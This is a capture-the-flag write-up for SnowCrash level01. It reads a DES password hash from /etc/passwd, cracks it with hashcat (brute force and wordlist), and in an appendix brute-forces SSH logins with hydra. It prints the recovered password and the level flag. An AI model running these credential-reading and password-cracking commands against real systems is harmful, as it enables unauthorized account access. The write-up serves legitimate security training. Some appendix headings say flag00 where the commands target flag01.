# Abstract

```shell
level01@SnowCrash:~$ cat /etc/passwd
[...]
flag01:42hDRfypTqqnw:3001:3001::/home/flag/flag01:/bin/bash
[...]
```

```shell
~$ hashcat --force -m 1500 -a 3 42hDRfypTqqnw -O
[...]
[s]tatus [p]ause [b]ypass [c]heckpoint [q]uit => s

Session..........: hashcat
Status...........: Running
Hash.Type........: descrypt, DES (Unix), Traditional DES
Hash.Target......: 42hDRfypTqqnw
Time.Started.....: Tue Nov 29 13:57:40 2022 (19 mins, 26 secs)
Time.Estimated...: Tue Nov 29 17:05:39 2022 (2 hours, 48 mins)
Guess.Mask.......: ?1?2?2?2?2?2?2 [7]
Guess.Charset....: -1 ?l?d?u, -2 ?l?d, -3 ?l?d*!$@_, -4 Undefined
Guess.Queue......: 7/8 (87.50%)
Speed.#1.........: 11976.2 kH/s (9.66ms) @ Accel:8 Loops:1024 Thr:1 Vec:8
Recovered........: 0/1 (0.00%) Digests, 0/1 (0.00%) Salts
Progress.........: 13845651456/134960504832 (10.26%)
Rejected.........: 0/13845651456 (0.00%)
Restore.Point....: 172288/1679616 (10.26%)
Restore.Sub.#1...: Salt:0 Amplifier:15360-16384 Iteration:0-1024
Candidates.#1....: Rws8zbi -> httkiy2

42hDRfypTqqnw:abcdefg

Session..........: hashcat
Status...........: Cracked
Hash.Type........: descrypt, DES (Unix), Traditional DES
Hash.Target......: 42hDRfypTqqnw
Time.Started.....: Tue Nov 29 13:57:40 2022 (45 mins, 52 secs)
Time.Estimated...: Tue Nov 29 14:43:32 2022 (0 secs)
Guess.Mask.......: ?1?2?2?2?2?2?2 [7]
Guess.Charset....: -1 ?l?d?u, -2 ?l?d, -3 ?l?d*!$@_, -4 Undefined
Guess.Queue......: 7/8 (87.50%)
Speed.#1.........: 11525.6 kH/s (10.14ms) @ Accel:8 Loops:1024 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests, 1/1 (100.00%) Salts
Progress.........: 32490622976/134960504832 (24.07%)
Rejected.........: 0/32490622976 (0.00%)
Restore.Point....: 404352/1679616 (24.07%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1024 Iteration:0-1024
Candidates.#1....: sarer93 -> 6bcgo09

Started: Tue Nov 29 13:47:44 2022
Stopped: Tue Nov 29 14:43:34 2022 
```

***

# Steps
Password information (together with other ones) of all users are stored in the passwd and shadows file and can be read with the respective permissions. [[1]](https://www.cyberciti.biz/faq/understanding-etcshadow-file/#:~:text=Password%20%3A%20Your%20encrypted%20password%20is,%241%24%20is%20MD5), [[2]](https://www.cyberciti.biz/faq/understanding-etcpasswd-file-format/), [[3]](https://www.linode.com/docs/guides/linux-users-and-groups/)

In our case shadows read permissions are not granted, but we can go through the passwd file [[4]](https://linux.die.net/man/5/passwd). For user _flag01_ the encrypted password is directly stored in that file.

```shell
level01@SnowCrash:~$ cat /etc/passwd
[...]
flag01:42hDRfypTqqnw:3001:3001::/home/flag/flag01:/bin/bash
[...]
```

The encryption used can then be found on the man page of shadow [[5]](https://man7.org/linux/man-pages/man5/shadow.5.html) and crypt [[6]](https://man7.org/linux/man-pages/man3/crypt.3.html).

As the value only contains 13 characters, it can be assumed that the default encryption was used, which is the Data Encryption Standard (DES). [[7]](https://en.wikipedia.org/wiki/Data_Encryption_Standard)

To decrypt the password we can use either hashcat or John the Ripper. [[8]](https://null-byte.wonderhowto.com/how-to/crack-shadow-hashes-after-getting-root-linux-system-0186386/)

In the following both approaches will be described.

## Hashcat Brute-force attack
For Ubuntu hashcat can be installed via package manager (APT) by using the following command[[9]](https://infosecscout.com/install-hashcat-on-ubuntu/):
```shell
sudo apt install hashcat
```
Basic tutorials ([[10]](https://linuxhint.com/hashcat-tutorial/), [[11]](https://null-byte.wonderhowto.com/how-to/hack-like-pro-crack-passwords-part-3-using-hashcat-0156543/)) give a rough overview on how hashcat can be used.

First of all we need to figure out the hash mode that is necessary to decrypt the given password. To see all modes available the --help functionality can be used.
```shell
hashcat --help
```
When searching for DES. we get two possible results:
```shell
[...]
14000 | DES (PT = $salt, key = $pass)                    | Raw Cipher, Known-Plaintext attack
[...]
```
and
```shell
[...]
1500 | descrypt, DES (Unix), Traditional DES            | Operating Systems
[...]
```
If you are unsure, which one to use, you can have a look at the example hashes on the hashcat wiki. [[12]](https://hashcat.net/wiki/doku.php?id=example_hashes)
For mode 14000 the hash would have the form `a28bc61d44bb815c:1172075784504605` and for mode 1500 the form `48c/R8JAv757A`.
In our case it is obviously the latter one.

Also the available attack modes can bee found here.
```shell
- [ Attack Modes ] -

  # | Mode
 ===+======
  0 | Straight
  1 | Combination
  3 | Brute-force
  6 | Hybrid Wordlist + Mask
  7 | Hybrid Mask + Wordlist
```

The mode 1500 seems to be the right fit and as we have no clue about the nature of the password we just take the attack type for brute-forcing [[13]](https://en.wikipedia.org/wiki/Brute-force_search) the password.

```shell
hashcat --force -m 1500 -a 3 42hDRfypTqqnw -O
```
With that modes Hashcat will now try to find valid passwords for 1-8 characters.

Guess.mask and Guess.charset can be modified, but also here the lack of knowledge about the password (lowercase, uppercase, digits etc.) would probably not add any value compared to the hashcat standard decryption, which is as follows:

For every possible amount of characters (1 -8) hashcat starts a separate attempt.
The mask itself can be also explicitly defined with the notation `?x`
for every character. `x` here stands for a defined charset. It can be directly modified in the mask provided within the used hashcat command. For example `?u?ld?ld` searches for a 3 character long password where the first character is an uppercase letter and the second and third character are lowercase letters or digits between 0 and 9.
Hashcat itself uses defined charsets (between 1 and 4) where i.e. `1` is defined as `?u` and `2` as `?ld`. In our example it would look as follows: `?1?2?2`.[[14]](https://hashcat.net/wiki/doku.php?id=mask_attack), [[15]](https://hashcat.net/forum/thread-8980.html)

If the password got decrypted it will be stored in the `hashcat.potfile`. [[16]](https://hashcat.net/wiki/doku.php?id=frequently_asked_questions#what_is_a_potfile
) If you try to decrypt it again, hashcat will not start the decryption but instead inform you that you could just simply check the password.

```shell
cd ~/.hashcat/
cat hashcat.potfile
```

In our case the result is as follows:
```shell
42hDRfypTqqnw:abcdefg
```
The decrypted password is `abcdefg`. With that we can switch to user _flag01_.
```shell
su flag01
```

```shell
getflag
```
With `f2av5il02puano7naaf6adaaf` as the password we can move on to _level02_. 
```shell
su level02
```

***

# Resources

[1] https://www.cyberciti.biz/faq/understanding-etcshadow-file/#:~:text=Password%20%3A%20Your%20encrypted%20password%20is,%241%24%20is%20MD5 

[2] https://www.cyberciti.biz/faq/understanding-etcpasswd-file-format/

[3] https://www.linode.com/docs/guides/linux-users-and-groups/

[4] https://linux.die.net/man/5/passwd

[5] https://man7.org/linux/man-pages/man5/shadow.5.html

[6] https://man7.org/linux/man-pages/man3/crypt.3.html

[7] https://en.wikipedia.org/wiki/Data_Encryption_Standard

[8] https://null-byte.wonderhowto.com/how-to/crack-shadow-hashes-after-getting-root-linux-system-0186386/

[9] https://infosecscout.com/install-hashcat-on-ubuntu/

[10] https://linuxhint.com/hashcat-tutorial/

[11] https://null-byte.wonderhowto.com/how-to/hack-like-pro-crack-passwords-part-3-using-hashcat-0156543/

[12] https://hashcat.net/wiki/doku.php?id=example_hashes

[13] https://en.wikipedia.org/wiki/Brute-force_search

[14] https://hashcat.net/wiki/doku.php?id=mask_attack

[15] https://hashcat.net/forum/thread-8980.html

[16] https://hashcat.net/wiki/doku.php?id=frequently_asked_questions#what_is_a_potfile


***

# Appendix

## What also worked

### Cracking the password for _flag00_ with hydra and a passwordlist

```shell
Desktop >> hydra -l flag01 -P 10-million-password-list-top-1000000.txt ssh://192.168.178.56:4242
Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2022-11-30 14:36:45
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 999998 login tries (l:1/p:999998), ~62500 tries per task
[DATA] attacking ssh://192.168.178.56:4242/
[STATUS] 116.00 tries/min, 116 tries in 00:01h, 999888 to do in 143:40h, 10 active
[STATUS] 88.67 tries/min, 266 tries in 00:03h, 999738 to do in 187:56h, 10 active
[STATUS] 73.71 tries/min, 516 tries in 00:07h, 999488 to do in 225:59h, 10 active
[4242][ssh] host: 192.168.178.56   login: flag01   password: abcdefg
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 6 final worker threads did not complete until end.
[ERROR] 6 targets did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2022-11-30 14:46:00
```

### Cracking the password for _flag00_ with hashcat and a passwordlist

```shell
hashcat --force -m 1500 -a 0 42hDRfypTqqnw wordlist.txt

Dictionary cache built:
* Filename..: wordlist.txt
* Passwords.: 999998
* Bytes.....: 9529105
* Keyspace..: 999998
* Runtime...: 0 secs

42hDRfypTqqnw:abcdefg

Session..........: hashcat
Status...........: Cracked
Hash.Type........: descrypt, DES (Unix), Traditional DES
Hash.Target......: 42hDRfypTqqnw
Time.Started.....: Fri Dec  2 17:23:13 2022 (1 sec)
Time.Estimated...: Fri Dec  2 17:23:14 2022 (0 secs)
Guess.Base.......: File (wordlist.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     2286 H/s (8.43ms) @ Accel:512 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests, 1/1 (100.00%) Salts
Progress.........: 2112/999998 (0.21%)
Rejected.........: 64/2112 (3.03%)
Restore.Point....: 0/999998 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidates.#1....: 123456 -> helena

Started: Fri Dec  2 17:23:03 2022
Stopped: Fri Dec  2 17:23:14 2022
```


### John the Ripper

sudo apt-get install john 
https://wiki.ubuntuusers.de/John_the_Ripper/

https://www.openwall.com/john/doc/OPTIONS.shtml

https://charlesreid1.com/wiki/John_the_Ripper/Shadow_File

